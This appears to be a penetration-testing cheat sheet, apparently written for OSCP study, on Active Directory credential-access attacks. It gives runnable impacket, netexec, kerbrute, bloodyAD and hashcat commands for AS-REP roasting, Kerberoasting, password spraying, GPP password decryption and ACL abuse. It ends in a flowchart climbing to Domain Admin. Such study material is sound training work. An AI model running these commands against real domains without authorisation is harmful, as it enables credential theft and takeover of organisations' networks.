# Active Directory — attacks (credential access)

[← Back to index](../README.md)

> These turn a low-priv domain user into more credentials. Crack offline with hashcat (banned-tool-free). Always try **password reuse / spraying** first — it's the most common OSCP path.

## AS-REP Roasting (no creds needed if you have a user list)

Users with **"Do not require Kerberos preauth"** leak a crackable hash with no auth.
```bash
impacket-GetNPUsers $DOMAIN/ -usersfile users.txt -no-pass -dc-ip $DC_IP -format hashcat
# with a valid cred, find them automatically:
impacket-GetNPUsers $DOMAIN/$USER:$PASS -request -dc-ip $DC_IP -format hashcat -outputfile asrep.txt
hashcat -m 18200 asrep.txt rockyou.txt
```

## Kerberoasting (needs any valid domain cred)

Service accounts with an **SPN** → request a TGS, crack it offline.
```bash
impacket-GetUserSPNs $DOMAIN/$USER:$PASS -dc-ip $DC_IP -request -outputfile tgs.txt
netexec ldap $DC -u $USER -p $PASS --kerberoasting kerb.txt
hashcat -m 13100 tgs.txt rockyou.txt
```
Service accounts are often over-privileged — a cracked SPN frequently lands you a local admin or Domain Admin.

## Password spraying (post-enum)

```bash
netexec smb $DC -u users.txt -p 'Welcome2026!' --continue-on-success    # one pass, many users
kerbrute passwordspray -d $DOMAIN --dc $DC users.txt 'Season2026!'
```
> Check lockout policy first (`--pass-pol`). Spray 1 password per round, wait out the observation window.

## Credentials in SYSVOL (GPP)

```bash
netexec smb $DC -u $USER -p $PASS -M gpp_password        # decrypts cpassword from Groups.xml
```

## ACL / object-control abuse (from BloodHound edges)

```bash
# GenericAll / GenericWrite on a USER -> set a fake SPN (targeted Kerberoast) or reset their password
net rpc password "victim" "NewPass123!" -U "$DOMAIN"/"$USER"%"$PASS" -S $DC
# ForceChangePassword:
impacket-changepasswd $DOMAIN/victim@$DC -newpass 'NewPass123!' -altuser $USER -altpass $PASS
# GenericAll on a GROUP -> add yourself:
bloodyAD -u $USER -p $PASS -d $DOMAIN --host $DC add groupMember "Target Group" $USER
# WriteDACL on the domain -> grant yourself DCSync (see lateral-movement)
# Targeted Kerberoast (GenericWrite -> add SPN -> roast -> remove):
targetedKerberoast.py -d $DOMAIN -u $USER -p $PASS
```

## Decision flow

```mermaid
flowchart TD
  A["low-priv domain user"] --> B{"BloodHound / enum shows..."}
  B -->|AS-REP roastable user| C["GetNPUsers -> hashcat 18200"]
  B -->|SPN account| D["GetUserSPNs -> hashcat 13100"]
  B -->|lockout headroom| E["spray a common password"]
  B -->|GPP in SYSVOL| F["gpp_password -> plaintext"]
  B -->|ACL edge| G["reset pw / add to group / DCSync rights"]
  C --> H["new credentials"]
  D --> H
  E --> H
  F --> H
  G --> H
  H --> I["validate everywhere -> lateral movement"]
```

Every new credential → re-validate against **every** host and re-run BloodHound as that user. Keep climbing until you reach a local admin on a host or Domain Admin.
